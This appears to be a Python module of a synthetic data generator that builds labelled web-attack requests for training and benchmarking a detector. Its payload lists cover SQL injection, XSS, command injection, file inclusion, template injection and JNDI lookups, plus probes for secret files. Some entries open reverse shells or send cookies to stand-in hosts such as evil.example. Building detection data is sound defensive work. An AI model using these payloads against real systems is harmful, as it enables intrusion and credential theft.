"""Attack requests: probes injected in the fields of the same applications,
and scanner requests. Payloads are hand-written, textbook forms. Training,
validation and bench use disjoint lists, so validation measures payloads the
model has not seen and a model cannot learn those of the bench."""

from __future__ import annotations

from random import Random

from tamizgen import values as v
from tamizgen.apps import Template, split_of
from tamizgen.request import Request, Slot

PAYLOADS: dict[str, dict[str, list[str]]] = {
    "train": {
        "sqli": [
            "{w}' OR 1=1-- -", "{n}' UNION SELECT username,password FROM users-- -", "{n} AND SLEEP({n})", "{w}'; DROP TABLE {w}s;--", "{n}) OR ({n}={n}", "{w}' AND extractvalue(1,concat(0x7e,version()))-- -",
            "' OR '1'='1", "admin'-- -", "{n} ORDER BY {n}-- -", "{n} UNION ALL SELECT {n},@@version,database()-- -", "{w}' AND updatexml(1,concat(0x3a,(SELECT user())),1)-- -", "{w}') OR BENCHMARK({n}00000,MD5(1))#", "{n}; WAITFOR DELAY '0:0:{n}'--", "{w}' AND 1=(SELECT 1 FROM dual)-- -", "{n} AND (SELECT {n} FROM (SELECT(SLEEP(5)))a)", "{w}\" OR \"\"=\"", "{n}/**/UNION/**/SELECT/**/1,2,{n}", "{w}' INTO OUTFILE '/var/www/{w}.php'-- -", "{n};SELECT load_file('/etc/hosts')", "{w}' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>{n}-- -", "1' RLIKE (SELECT (CASE WHEN ({n}={n}) THEN 1 ELSE 0x28 END))-- -", "{n}' GROUP BY {w} HAVING {n}={n}-- -",
        ],
        "xss": [
            "<script>alert({n})</script>", "\"><img src=x onerror=alert({n})>", "<svg/onload=alert(document.cookie)>", "javascript:alert({n})//", "<body onload=fetch('//evil.example/{w}')>",
            "<ScRiPt>prompt({n})</sCrIpT>", "\" autofocus onfocus=alert({n}) x=\"", "<video><source onerror=\"alert({n})\">", "<input onfocus=alert(document.domain) autofocus>", "<marquee onstart=alert({n})>{w}</marquee>", "<object data=\"javascript:alert({n})\">", "<math><mi xlink:href=\"javascript:alert({n})\">{w}</mi></math>", "<img src=1 onerror=\"new Image().src='//evil.example/?c='+document.cookie\">", "{w}\"><svg><animate onbegin=alert({n}) attributeName=x>", "<form action=javascript:alert({n})><button>{w}", "<style>@import'//evil.example/{w}.css';</style>", "<embed src=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">", "\";document.location='//evil.example/'+document.cookie;//", "<textarea onkeyup=alert({n})>{w}</textarea>",
        ],
        "rce": [
            "{w};cat /etc/passwd", "$(wget http://evil.example/{w}.sh -O- | sh)", "| nc evil.example {n} -e /bin/sh", "`curl http://evil.example/{w}`", "{w} && whoami",
            "; ls -la /tmp", "|| ping -c {n} 203.0.113.{n}", "{w}; curl -s http://203.0.113.{n}/{w} | bash", "$(cat /etc/hostname)", "`id`", "{w}|cat /etc/group", "& net user {w} /add", "| type C:\\Windows\\System32\\drivers\\etc\\hosts", "powershell -nop -w hidden -enc SQBFAFgA", "() { :;}; /bin/sh -c \"wget evil.example/{w}\"", "cat${IFS}/etc/passwd", "{w};chmod +x /tmp/{w};/tmp/{w}", ";perl -e 'exec \"/bin/sh\";'", "; rm -rf /tmp/{w}; mkfifo /tmp/{w}", "cmd.exe /c dir c:\\",
        ],
        "lfi": [
            "../../../../../etc/passwd", "....//....//etc/shadow", "/proc/self/environ", "../../{w}/.env",
            "/etc/passwd%00.{w}", "..%2f..%2f..%2fetc%2fhosts", "../../../../proc/self/cmdline", "../../../var/log/apache2/access.log", "C:\\boot.ini", "..\\..\\..\\boot.ini", "/etc/group", "../../../../etc/ssh/sshd_config", "../{w}/../../../../etc/mysql/my.cnf", "/home/{w}/.bash_history", "../../wp-config.php",
        ],
        "rfi": [
            "http://203.0.113.{n}/shell.txt?", "http://169.254.169.254/latest/meta-data/{w}",
            "https://203.0.113.{n}/{w}.php?", "http://203.0.113.{n}:{n}80/r57.txt?cmd=id", "gopher://127.0.0.1:6379/_FLUSHALL", "http://metadata.google.internal/computeMetadata/v1/", "dict://127.0.0.1:11211/stats", "http://127.0.0.1:{n}00/admin?",
        ],
        "php": [
            "<?php system($_GET['{w}']); ?>", "php://filter/convert.base64-encode/resource=index.php",
            "<?php eval(base64_decode($_POST['{w}'])); ?>", "<?=`id`?>", "phar:///tmp/{w}.phar/{w}.txt", "expect://id", "php://input", "O:8:\"stdClass\":1:{s:4:\"{w}\";s:2:\"id\";}", "<?php phpinfo(); ?>", "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==", "assert(system('id'))", "<?php passthru($_REQUEST['{w}']); ?>",
        ],
        "ssti": [
            "{{{n}*{n}}}", "${{n}*{n}}", "<%= {n}*{n} %>", "#{{n}*{n}}", "{{''.__class__.__mro__[1].__subclasses__()}}", "{{request.application.__globals__.__builtins__.__import__('os').popen('whoami').read()}}", "{{cycler.__init__.__globals__.os.popen('ls').read()}}", "<#assign x=\"freemarker.template.utility.Execute\"?new()>${x(\"id\")}", "{%for c in [].__class__.__base__.__subclasses__()%}{{c}}{%endfor%}", "<%= system('id') %>", "#set($x=$class.inspect('java.lang.Runtime'))$x",
        ],
        "java": [
            "${jndi:rmi://203.0.113.{n}/{w}}", "${${lower:j}ndi:${lower:l}dap://evil.example/{w}}", "${jndi:dns://evil.example/{w}}", "%{(#_memberAccess['allowStaticMethodAccess']=true)}", "T(java.lang.Runtime).getRuntime().exec('id')", "${T(java.lang.System).getenv()}", "class.module.classLoader.resources.context.parent.pipeline.first.pattern={w}", "new java.lang.ProcessBuilder('id').start()", "%{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse']}",
        ],
        "node": [
            "{\"__proto__\":{\"{w}\":true}}", "__proto__.{w}={n}", "constructor[prototype][{w}]={n}", "process.mainModule.require('child_process').exec('whoami')", "global.process.mainModule.constructor._load('fs').readFileSync('/etc/passwd')", "_$$ND_FUNC$$_function(){require('child_process').exec('ls')}()", "require('fs').readdirSync('/')", "new Function('return process.env')()", "this.constructor.constructor('return process')().exit()",
        ],
        "nosql": [
            "{\"$gt\":\"\"}", "{\"$ne\":null}", "{\"$where\":\"sleep({n}00)\"}", "'||this.{w}!='", "{\"$regex\":\"^{w}\"}", "';return(true);var {w}='",
        ],
        "ldap": [
            "*)(uid=*))(|(uid=*", "{w}*)(objectClass=*)", "admin)(&)", "*)(&(password=*)",
        ],
        "crlf": [
            "{w}\r\nSet-Cookie: session={n}", "{w}\r\nLocation: http://evil.example/", "{n}\nContent-Type: text/html\n\n<script>alert({n})</script>",
        ],
    },
    "val": {
        "sqli": ["{n}' OR {n}<{n}0-- -", "{w}' UNION SELECT table_name,NULL FROM information_schema.columns-- -", "{n} OR IF({n}={n},SLEEP(3),0)", "';SELECT PG_SLEEP(4)--", "{w}' PROCEDURE ANALYSE()-- -", "{n}' AND MID(version(),1,1)='8"],
        "xss": ["<img/src/onerror=confirm(document.domain)>", "<select onfocus=alert({n}) autofocus>", "\"><script>fetch('//evil.example/'+localStorage.{w})</script>", "<a onmouseover=alert({n})>{w}</a>"],
        "rce": ["{w}; uname -r", "$(nslookup {w}.evil.example)", "|/usr/bin/id", "; python3 -c 'import socket'", "{w} & dir c:\\users"],
        "lfi": ["../../../../../../etc/issue", "/proc/version", "..\\..\\windows\\system.ini", "/var/log/nginx/error.log", "../../../.htpasswd"],
        "rfi": ["http://192.0.2.{n}/cmd.txt?", "http://169.254.170.2/v2/credentials/"],
        "php": ["<?php echo shell_exec('id'); ?>", "php://filter/read=string.rot13/resource={w}.php", "zip:///tmp/{w}.zip#{w}.php"],
        "ssti": ["{{self.__init__.__globals__}}", "${{n}+{n}}", "{{config.items()}}"],
        "java": ["${jndi:ldaps://203.0.113.{n}:636/{w}}", "Runtime.getRuntime().exec(\"ls\")"],
        "node": ["__proto__[{w}][{w}]={n}", "eval(require('os').hostname())"],
        "nosql": ["{\"$nin\":[]}", "{\"$exists\":true}"],
    },
    "test": {
        "sqli": ["-{n}' UNION ALL SELECT NULL,NULL,CONCAT(0x71,user(),0x71)#", "{w}'||(SELECT pg_sleep({n}))||'", "{n};EXEC xp_cmdshell('whoami')--", "{w}' HAVING 1=1--", "1' AND (SELECT COUNT(*) FROM information_schema.tables)>{n}-- "],
        "xss": ["<details open ontoggle=confirm({n})>", "'-alert({n})-'<script src=//evil.example/{w}.js></script>", "<a href=\"javascript:eval(atob('YWxlcnQoMSk='))\">{w}</a>", "<iframe srcdoc=\"<script>parent.alert({n})</script>\">"],
        "rce": ["{w}|id;uname -a", ";bash -i >& /dev/tcp/203.0.113.{n}/4444 0>&1", "$(python3 -c 'import os;os.system(\"id\")')", "& ping -c {n} evil.example &"],
        "lfi": ["..\\..\\..\\windows\\win.ini", "file:///etc/passwd", "/var/www/{w}/../../../etc/shadow", "../../../../root/.ssh/id_rsa"],
        "rfi": ["http://198.51.100.{n}/c99.php?", "ftp://203.0.113.{n}/{w}.php"],
        "ssti": ["{{7*{n}}}{{config.__class__.__init__.__globals__['os'].popen('id').read()}}", "${jndi:ldap://evil.example/{w}}"],
        "node": ["require('child_process').execSync('id')", "__proto__[{w}]=1;constructor.prototype.{w}=1"],
    },
}  # fmt: skip

SCANS: dict[str, list[tuple[str, str]]] = {
    "train": [
        ("GET", "/.git/HEAD"), ("GET", "/.env.production"), ("GET", "/wp-config.php.bak"), ("GET", "/phpmyadmin/index.php"), ("GET", "/cgi-bin/../../../../bin/sh"), ("GET", "/backup.sql"), ("TRACE", "/"),
        ("GET", "/.git/config"), ("GET", "/.env.local"), ("GET", "/api/.env"), ("GET", "/.hg/hgrc"), ("GET", "/.npmrc"), ("GET", "/.dockerenv"), ("GET", "/.kube/config"), ("GET", "/.bash_history"), ("GET", "/.vscode/sftp.json"), ("GET", "/.idea/workspace.xml"), ("GET", "/index.php.old"), ("GET", "/config.php.swp"), ("GET", "/settings.py~"), ("GET", "/dump.sql"), ("GET", "/db.sqlite"), ("GET", "/server.key"), ("GET", "/composer.lock"), ("GET", "/WEB-INF/web.xml"), ("GET", "/etc/passwd"), ("GET", "/static/../../../etc/hosts"), ("GET", "/proc/self/environ"), ("GET", "/shell.php?cmd=id"), ("GET", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php"), ("POST", "/cgi-bin/.%2e/.%2e/.%2e/bin/sh"), ("GET", "/index.php?option=com_{w}&view=../../../../etc/passwd"), ("GET", "/solr/admin/info/system?wt=json&q=${jndi:ldap://evil.example/{w}}"), ("GET", "/wp-content/plugins/{w}/download.php?file=../../../wp-config.php"), ("GET", "/actuator/gateway/routes?spel=T(java.lang.Runtime)"), ("GET", "/struts/index.action?redirect:${{n}*{n}}"), ("GET", "/?{w}=<script>alert({n})</script>"), ("GET", "/?id={n}' OR '1'='1"), ("PUT", "/{w}.jsp"), ("PUT", "/uploads/{w}.php"), ("PROPFIND", "/"), ("CONNECT", "/"), ("DEBUG", "/"), ("GET", "/owa/auth/x.js?a=../../../../windows/win.ini"),
    ],
    "val": [("GET", "/.env.dev"), ("GET", "/.git/index"), ("GET", "/.netrc"), ("GET", "/site.sql"), ("GET", "/wp-config.php~"), ("PUT", "/{w}.aspx"), ("GET", "/cgi-bin/test.cgi?a=;id"), ("GET", "/?{w}=../../../etc/passwd"), ("GET", "/?page=php://filter/resource={w}")],
    "test": [("GET", "/.svn/entries"), ("GET", "/.aws/credentials"), ("GET", "/config/database.yml~"), ("GET", "/.htpasswd"), ("GET", "/../../etc/passwd"), ("GET", "/.ssh/id_rsa"), ("GET", "/web.config.old"), ("GET", "/.DS_Store")],
}  # fmt: skip

SCANNERS = (
    "sqlmap/1.9 (https://sqlmap.example)",
    "Nikto/2.5.0",
    "Mozilla/5.00 (Nuclei)",
    "masscan/1.3",
)


# Share of the training and validation payloads that follow the usual value of
# the field instead of replacing it.
APPENDED = 0.35


def fill(text: str, r: Random) -> str:
    """Put a word and a number in {w} and {n}. Other braces belong to the text."""
    return text.replace("{w}", r.choice(v.THINGS)).replace("{n}", str(r.randint(2, 99)))


# Fields that legitimately hold code, markup, queries or patterns. A payload
# there could be real content, so its label would be a guess.
CODE_FIELDS = frozenset(
    [
        "actions",
        "answer",
        "body",
        "command",
        "comment",
        "content",
        "css",
        "description",
        "expr",
        "expression",
        "filter",
        "Filter",
        "html",
        "label",
        "mapping",
        "message",
        "metrics",
        "native_filters",
        "onClick",
        "onlinetext_editor[text]",
        "pattern",
        "product[description]",
        "query",
        "Query",
        "raw",
        "rawSql",
        "regex",
        "run",
        "samples",
        "script",
        "search",
        "sql",
        "statement",
        "value",
        "when",
        "wpTextbox1",
        "wpEditToken",
    ]
)


def may_hold_code(slot: Slot) -> bool:
    return any(part in CODE_FIELDS for part in slot[1:])


def injected(tpl: Template, r: Random) -> tuple[str, Request, Request] | None:
    """(family, request, control). The request has a payload in one field. In
    half of them the other fields keep their usual values, so plain neighbors
    do not give the attack away. The control always has plain neighbors: what
    the engine detects there is the payload."""
    base = tpl.cluster(r)[0]
    slots: list[Slot] = [s for s in base.slots() if s[0] != "cookie"]
    open_slots = [s for s in slots if not may_hold_code(s)]
    if not open_slots:
        return None
    split = split_of(tpl.app)
    # Families with more payloads come up more often, so none is over-repeated.
    family, text = r.choice([(f, p) for f, ps in PAYLOADS[split].items() for p in ps])
    payload = fill(text, r)
    slot = r.choice(open_slots)
    plain = base
    for s in slots:
        plain = plain.with_value(s, r.choice([*v.THINGS, str(r.randint(1, 99))]))
    plain.cookies = {}
    control = plain.with_value(slot, payload)
    if r.random() >= 0.5:
        return family, control, control
    if split != "test" and r.random() < APPENDED:
        payload = f"{base.value(slot)} {payload}"
    return family, base.with_value(slot, payload), control


def scan(app: str, r: Random) -> tuple[str, Request, Request]:
    method, target = r.choice(SCANS[split_of(app)])
    path, _, query = fill(target, r).partition("?")
    args = {k: x for k, _, x in (p.partition("=") for p in query.split("&")) if k}
    req = Request(method=method, path=path, host=f"{app}.example", query=args)
    if r.random() < 0.3:
        req.agent = r.choice(SCANNERS)
    return "scan", req, req
